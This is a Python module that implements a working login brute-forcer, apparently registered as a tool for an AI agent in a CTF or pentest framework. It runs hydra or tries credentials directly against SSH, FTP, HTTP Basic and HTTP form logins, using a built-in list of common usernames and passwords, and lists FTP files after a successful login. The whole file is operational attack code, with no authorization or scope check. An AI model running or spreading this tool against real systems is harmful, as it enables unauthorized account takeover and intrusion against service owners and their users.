"""
Login Bruteforcer — Attempt credential attacks against services.
Uses hydra CLI if available, falls back to pure Python attempts.
FREE — no API key needed.
"""
from __future__ import annotations

import subprocess
import structlog
import httpx
import socket
import ftplib

logger = structlog.get_logger()

# Common CTF credentials
COMMON_USERS = ["admin", "root", "user", "test", "guest", "administrator", "ftp", "anonymous"]
COMMON_PASSWORDS = [
    "admin", "password", "123456", "root", "toor", "pass", "test", "guest",
    "letmein", "changeme", "default", "1234", "12345678", "qwerty",
    "admin123", "password123", "welcome", "monkey", "dragon", "master",
    "abc123", "login", "passw0rd", "p@ssw0rd", "admin@123",
    "", "ftp", "anonymous",
]


def bruteforce(
    target: str,
    service: str = "ssh",
    username: str = "",
    usernames: list[str] | None = None,
    passwords: list[str] | None = None,
    port: int = 0,
    timeout: int = 120,
) -> dict:
    """
    Attempt login bruteforce against a target service.

    Args:
        target: Target IP or hostname
        service: Service to attack (ssh, ftp, http-get, http-post-form)
        username: Single username to try (or empty to try common list)
        usernames: List of usernames to try
        passwords: List of passwords to try
        port: Service port (0 = default for service)
        timeout: Max seconds to wait
    """
    logger.info("Login bruteforce", target=target, service=service)

    user_list = usernames or ([username] if username else COMMON_USERS)
    pass_list = passwords or COMMON_PASSWORDS

    # Try hydra first
    try:
        cmd = ["hydra"]
        if len(user_list) == 1:
            cmd.extend(["-l", user_list[0]])
        else:
            # Write temp user list
            import tempfile, os
            user_file = tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False)
            user_file.write("\n".join(user_list))
            user_file.close()
            cmd.extend(["-L", user_file.name])

        pass_file = None
        import tempfile, os
        pass_file = tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False)
        pass_file.write("\n".join(pass_list))
        pass_file.close()
        cmd.extend(["-P", pass_file.name])

        if port:
            cmd.extend(["-s", str(port)])
        cmd.extend(["-t", "4", "-f", target, service])

        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)

        # Clean up temp files
        for f in [user_file, pass_file]:
            if f:
                try:
                    os.unlink(f.name)
                except Exception:
                    pass

        found_creds = []
        for line in result.stdout.split("\n"):
            if "login:" in line.lower() and "password:" in line.lower():
                found_creds.append(line.strip())

        return {
            "target": target,
            "service": service,
            "credentials_found": found_creds,
            "total_found": len(found_creds),
            "method": "hydra",
        }
    except (FileNotFoundError, subprocess.TimeoutExpired):
        pass

    # Python fallback
    found_creds = []

    if service == "ftp":
        found_creds = _bruteforce_ftp(target, port or 21, user_list, pass_list)
    elif service == "ssh":
        found_creds = _bruteforce_ssh(target, port or 22, user_list, pass_list)
    elif service in ("http-get", "http"):
        found_creds = _bruteforce_http_basic(target, port or 80, user_list, pass_list)
    elif service == "http-post-form":
        found_creds = _bruteforce_http_post(target, port or 80, user_list, pass_list)

    return {
        "target": target,
        "service": service,
        "credentials_found": found_creds,
        "total_found": len(found_creds),
        "method": "python",
    }


def _bruteforce_ftp(target: str, port: int, users: list, passwords: list) -> list:
    """Try FTP login with credential pairs."""
    found = []
    for user in users:
        for pwd in passwords:
            try:
                ftp = ftplib.FTP()
                ftp.connect(target, port, timeout=5)
                ftp.login(user, pwd)
                found.append({"username": user, "password": pwd, "service": "ftp"})
                logger.info("FTP credential found", username=user)
                # List files after successful login
                try:
                    files = ftp.nlst()
                    found[-1]["files"] = files[:20]
                except Exception:
                    pass
                ftp.quit()
                return found  # Return on first success
            except Exception:
                continue
    return found


def _bruteforce_ssh(target: str, port: int, users: list, passwords: list) -> list:
    """Try SSH login (requires paramiko)."""
    import time
    found = []
    try:
        import paramiko
    except ImportError:
        logger.warning("paramiko not installed, skipping SSH bruteforce")
        return [{"error": "Install paramiko for SSH bruteforce: pip install paramiko"}]

    banner_errors = 0
    for user in users:
        for pwd in passwords:
            try:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(target, port=port, username=user, password=pwd,
                             timeout=8, allow_agent=False, look_for_keys=False,
                             banner_timeout=10)
                found.append({"username": user, "password": pwd, "service": "ssh"})
                logger.info("SSH credential found", username=user)
                client.close()
                return found
            except paramiko.AuthenticationException:
                # Wrong creds, keep going
                time.sleep(0.2)
                continue
            except paramiko.SSHException as e:
                # Banner/protocol error — server is rate-limiting, slow down
                banner_errors += 1
                if banner_errors > 5:
                    logger.warning("Too many SSH banner errors, server may be blocking", target=target, port=port)
                    return found
                time.sleep(2)
                continue
            except Exception:
                time.sleep(0.3)
                continue
    return found


def _bruteforce_http_basic(target: str, port: int, users: list, passwords: list) -> list:
    """Try HTTP Basic Auth login."""
    found = []
    url = f"http://{target}:{port}/"
    for user in users:
        for pwd in passwords:
            try:
                with httpx.Client(timeout=5, verify=False) as client:
                    resp = client.get(url, auth=(user, pwd))
                    if resp.status_code == 200:
                        found.append({"username": user, "password": pwd, "service": "http-basic"})
                        logger.info("HTTP Basic credential found", username=user)
                        return found
            except Exception:
                continue
    return found


def _bruteforce_http_post(target: str, port: int, users: list, passwords: list) -> list:
    """Try HTTP POST form login (common pattern)."""
    found = []
    url = f"http://{target}:{port}/login"
    for user in users:
        for pwd in passwords:
            try:
                with httpx.Client(timeout=5, follow_redirects=True, verify=False) as client:
                    resp = client.post(url, data={"username": user, "password": pwd})
                    # Consider success if redirected to dashboard or no "invalid" in response
                    text = resp.text.lower()
                    if resp.status_code == 200 and not any(
                        err in text for err in ["invalid", "incorrect", "wrong", "failed", "error", "denied"]
                    ):
                        found.append({"username": user, "password": pwd, "service": "http-post"})
                        logger.info("HTTP POST credential found", username=user)
                        return found
            except Exception:
                continue
    return found


TOOLS = {
    "bruteforce": {
        "function": bruteforce,
        "description": "Bruteforce login credentials against SSH, FTP, HTTP services.",
    },
}
